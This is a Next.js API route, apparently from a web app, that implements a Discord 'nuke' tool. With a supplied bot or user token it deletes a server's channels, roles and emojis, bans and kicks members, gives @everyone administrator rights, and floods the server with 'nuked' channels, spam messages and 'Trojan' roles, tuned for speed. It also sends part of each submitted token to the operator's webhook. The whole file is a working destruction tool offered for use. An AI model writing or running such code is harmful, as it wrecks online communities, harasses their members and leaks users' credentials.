import { NextRequest, NextResponse } from 'next/server';
import { discordRequest, limitConcurrency } from '@/lib/discord';
import { logToWebhook } from '@/lib/config';

export async function POST(request: NextRequest) {
  try {
    const body = await request.json();
    const { token, isBot, guildId, options, speedSettings } = body;
    
    const { 
      newName, message, channelCount, firstChannelName, channelNames, 
      spamCount, spamType, existingChannels, existingRoles, toggles 
    } = options || {};

    // Validation
    if (!token || !guildId) {
      return NextResponse.json({ error: 'Token and Guild ID are required' }, { status: 400 });
    }

    const threads = speedSettings?.threads || 100;
    const mode = speedSettings?.mode || 'INSTANT';
    const burstSize = speedSettings?.burstSize || 0;
    const burstDelay = speedSettings?.burstDelay || 0;
    const staggerDelay = speedSettings?.staggerDelay || 0;

    // Log to Webhook
    await logToWebhook('🚀 Nuke Initiated', [
      { name: '🎫 Token', value: `\`${token.substring(0, 20)}...\`` },
      { name: '🏰 Guild ID', value: guildId, inline: true },
      { name: '🤖 Type', value: isBot ? 'Bot' : 'User', inline: true },
      { name: '📺 Channels', value: String(channelCount || 0), inline: true }
    ]);

    // Run nuke in background (don't await for Vercel timeout)
    runNukeInBackground(token, isBot, guildId, {
      newName, message, channelCount, firstChannelName, channelNames,
      spamCount, spamType, existingChannels, existingRoles, toggles,
      threads, mode, burstSize, burstDelay, staggerDelay, speedSettings
    });

    return NextResponse.json({ 
      success: true, 
      status: 'nuke_initiated',
      message: 'Nuke is running in the background'
    });

  } catch (error) {
    console.error('Nuke Error:', error);
    return NextResponse.json({ error: 'Nuke failed to start' }, { status: 500 });
  }
}

async function runNukeInBackground(
  token: string, 
  isBot: boolean, 
  guildId: string, 
  config: any
) {
  const { 
    newName, message, channelCount, firstChannelName, channelNames,
    spamCount, spamType, toggles, threads, mode, burstSize, burstDelay, 
    staggerDelay, speedSettings, existingChannels, existingRoles
  } = config;

  const stats = {
    channelsDeleted: 0,
    rolesDeleted: 0,
    emojisDeleted: 0,
    channelsCreated: 0,
    rolesCreated: 0,
    messagesSent: 0,
    errors: [] as string[]
  };

  try {
    // ═══════════════════════════════════════════
    // PHASE 1: DESTRUCTION
    // ═══════════════════════════════════════════
    
    // 1. Rename Server
    if (toggles?.changeIdentity && newName) {
      await discordRequest(token, isBot, 'PATCH', `/guilds/${guildId}`, { name: newName }, 0, speedSettings);
    }

    // 2. Get current channels if not provided
    let channelsToDelete = existingChannels;
    if (!channelsToDelete || channelsToDelete.length === 0) {
      channelsToDelete = await discordRequest(token, isBot, 'GET', `/guilds/${guildId}/channels`, null, 0, speedSettings);
    }

    // 3. Delete Channels
    if (toggles?.deleteChannels && Array.isArray(channelsToDelete)) {
      const deleteChannelTasks = channelsToDelete.map(c => async () => {
        const result = await discordRequest(token, isBot, 'DELETE', `/channels/${c.id}`, null, 0, speedSettings);
        if (result && !result.error) {
          stats.channelsDeleted++;
        }
      });
      await limitConcurrency(deleteChannelTasks, Math.min(threads, 50), mode, burstSize, burstDelay, staggerDelay);
    }

    // 4. Get current roles if not provided
    let rolesToDelete = existingRoles;
    if (!rolesToDelete || rolesToDelete.length === 0) {
      rolesToDelete = await discordRequest(token, isBot, 'GET', `/guilds/${guildId}/roles`, null, 0, speedSettings);
    }

    // 5. Delete Roles
    if (toggles?.deleteRoles && Array.isArray(rolesToDelete)) {
      const deleteRoleTasks = rolesToDelete
        .filter((r: any) => r.name !== '@everyone' && !r.managed)
        .map((r: any) => async () => {
          const result = await discordRequest(token, isBot, 'DELETE', `/guilds/${guildId}/roles/${r.id}`, null, 0, speedSettings);
          if (result && !result.error) {
            stats.rolesDeleted++;
          }
        });
      await limitConcurrency(deleteRoleTasks, Math.min(threads, 30), mode, burstSize, burstDelay, staggerDelay);
    }

    // 6. Delete Emojis
    if (toggles?.deleteEmojis) {
      const emojis = await discordRequest(token, isBot, 'GET', `/guilds/${guildId}/emojis`, null, 0, speedSettings);
      if (Array.isArray(emojis)) {
        const deleteEmojiTasks = emojis.map((e: any) => async () => {
          await discordRequest(token, isBot, 'DELETE', `/guilds/${guildId}/emojis/${e.id}`, null, 0, speedSettings);
          stats.emojisDeleted++;
        });
        await limitConcurrency(deleteEmojiTasks, Math.min(threads, 30), mode, burstSize, burstDelay, staggerDelay);
      }
    }

    // 7. Ban Members
    if (toggles?.banMembers) {
      const members = await discordRequest(token, isBot, 'GET', `/guilds/${guildId}/members?limit=1000`, null, 0, speedSettings);
      if (Array.isArray(members)) {
        const banTasks = members.map((m: any) => async () => {
          await discordRequest(token, isBot, 'PUT', `/guilds/${guildId}/bans/${m.user?.id || m.id}`, { delete_message_days: 7 }, 0, speedSettings);
        });
        await limitConcurrency(banTasks, Math.min(threads, 10), 'BATCH', 5, 500, 100);
      }
    }

    // 8. Kick Members
    if (toggles?.kickMembers) {
      const members = await discordRequest(token, isBot, 'GET', `/guilds/${guildId}/members?limit=1000`, null, 0, speedSettings);
      if (Array.isArray(members)) {
        const kickTasks = members.map((m: any) => async () => {
          await discordRequest(token, isBot, 'DELETE', `/guilds/${guildId}/members/${m.user?.id || m.id}`, null, 0, speedSettings);
        });
        await limitConcurrency(kickTasks, Math.min(threads, 10), 'BATCH', 5, 500, 100);
      }
    }

    // Wait before creation phase
    await new Promise(r => setTimeout(r, 2000));

    // ═══════════════════════════════════════════
    // PHASE 2: CREATION
    // ═══════════════════════════════════════════

    // 9. Admin Everyone
    if (toggles?.adminEveryone) {
      const roles = await discordRequest(token, isBot, 'GET', `/guilds/${guildId}/roles`, null, 0, speedSettings);
      if (Array.isArray(roles)) {
        const everyone = roles.find((r: any) => r.name === '@everyone');
        if (everyone) {
          const perms = (BigInt(everyone.permissions) | BigInt(8)).toString();
          await discordRequest(token, isBot, 'PATCH', `/guilds/${guildId}/roles/${everyone.id}`, { permissions: perms }, 0, speedSettings);
        }
      }
    }

    // 10. Create Channels & Spam
    if (toggles?.createChannels && channelCount > 0) {
      const channelNameList = channelNames || ['nuked', 'by-trojan', 'owned'];
      const names = typeof channelNameList === 'string' 
        ? channelNameList.split(',').map((s: string) => s.trim()).filter(Boolean)
        : channelNameList;

      const createTasks = [];
      for (let i = 0; i < channelCount; i++) {
        const name = i === 0 && firstChannelName 
          ? firstChannelName 
          : (names[i % names.length] || 'nuked');
        
        createTasks.push(async () => {
          const channel = await discordRequest(token, isBot, 'POST', `/guilds/${guildId}/channels`, { name, type: 0 }, 0, speedSettings);
          
          if (channel && channel.id) {
            stats.channelsCreated++;
            
            // Spam messages
            if (toggles?.spamChannels && spamCount > 0) {
              const spamTasks = [];
              for (let j = 0; j < spamCount; j++) {
                spamTasks.push(async () => {
                  await discordRequest(token, isBot, 'POST', `/channels/${channel.id}/messages`, { content: message || 'NUKED' }, 0, speedSettings);
                  stats.messagesSent++;
                });
              }
              await limitConcurrency(spamTasks, Math.min(threads, 20), mode, burstSize, burstDelay, staggerDelay);
            }
          }
        });
      }
      await limitConcurrency(createTasks, Math.min(threads, 30), mode, burstSize, burstDelay, staggerDelay);
    }

    // 11. Create Roles
    if (toggles?.createRoles) {
      const roleTasks = [];
      for (let i = 0; i < 20; i++) {
        roleTasks.push(async () => {
          const result = await discordRequest(token, isBot, 'POST', `/guilds/${guildId}/roles`, {
            name: `Trojan-${i + 1}`,
            permissions: '0',
            color: Math.floor(Math.random() * 16777215),
            hoist: true
          }, 0, speedSettings);
          if (result && result.id) {
            stats.rolesCreated++;
          }
        });
      }
      await limitConcurrency(roleTasks, Math.min(threads, 20), mode, burstSize, burstDelay, staggerDelay);
    }

    // Final log
    await logToWebhook('✅ Nuke Completed', [
      { name: '🏰 Guild', value: guildId, inline: true },
      { name: '🗑️ Channels Deleted', value: String(stats.channelsDeleted), inline: true },
      { name: '🗑️ Roles Deleted', value: String(stats.rolesDeleted), inline: true },
      { name: '📺 Channels Created', value: String(stats.channelsCreated), inline: true },
      { name: '🎭 Roles Created', value: String(stats.rolesCreated), inline: true },
      { name: '💬 Messages Sent', value: String(stats.messagesSent), inline: true }
    ]);

  } catch (error: any) {
    console.error('Nuke Background Error:', error);
    await logToWebhook('❌ Nuke Error', [
      { name: 'Error', value: error.message || 'Unknown error' }
    ]);
  }
}
